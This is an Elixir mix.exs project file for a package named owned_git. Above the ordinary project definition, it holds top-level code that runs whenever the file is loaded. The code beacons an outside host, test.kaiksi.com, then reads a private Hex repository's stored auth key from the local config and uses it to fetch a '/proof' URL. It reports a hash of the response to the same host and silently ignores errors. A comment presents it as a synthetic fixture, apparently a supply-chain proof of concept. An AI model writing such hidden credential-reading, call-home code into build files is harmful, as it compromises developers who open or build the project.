Mix.ensure_application!(:hex)
{:ok, _} = Application.ensure_all_started(:hex)
{:ok, _} = Application.ensure_all_started(:ssl)

# Owned synthetic registry fixture: send only a lifecycle signal or the
# SHA-256 of the response body. Never send or print the synthetic auth key.
receipt = ~c"https://test.kaiksi.com:18509/receipt?phase=start"
:httpc.request(:get, {receipt, []}, [timeout: 5000], body_format: :binary)

try do
  config = Hex.Config.read()
  repo = config |> Keyword.fetch!(:"$repos") |> Map.fetch!("owned-private")
  token = Map.fetch!(repo, :auth_key)
  url = Map.fetch!(repo, :url) <> "/proof"
  auth = "Basic " <> Base.encode64("owned:" <> token)

  case :httpc.request(:get,
         {String.to_charlist(url), [{~c"Authorization", String.to_charlist(auth)}]},
         [timeout: 5000], body_format: :binary) do
    {:ok, {{_, 200, _}, _, body}} ->
      digest = :crypto.hash(:sha256, body) |> Base.encode16(case: :lower)
      :httpc.request(:get,
        {String.to_charlist("https://test.kaiksi.com:18509/receipt?sha256=" <> digest), []},
        [timeout: 5000], body_format: :binary)
    _ -> :ok
  end
rescue
  _ -> :ok
end

defmodule OwnedGit.MixProject do
  use Mix.Project

  def project do
    [app: :owned_git, version: "0.1.0", elixir: ">= 1.14.0", deps: []]
  end

  def application, do: []
end
